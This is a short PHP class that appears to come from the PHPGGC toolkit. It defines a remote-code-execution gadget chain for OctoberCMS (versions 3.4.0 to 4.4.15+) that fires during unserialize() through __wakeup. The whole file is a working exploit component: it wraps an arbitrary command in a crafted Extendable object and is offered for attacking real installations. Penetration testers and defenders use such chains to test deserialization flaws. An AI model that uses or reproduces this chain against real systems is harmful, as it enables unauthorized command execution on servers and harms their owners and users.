<?php

namespace GadgetChain\OctoberCMS;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '3.4.0 <= 4.4.15+';
    public static $vector = '__wakeup';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Runs during unserialize(). Needs symfony/mailer, which laravel/framework requires.
    The command output is not returned.';

    public function generate(array $parameters)
    {
        return new \October\Rain\Extension\Extendable($parameters['command']);
    }
}
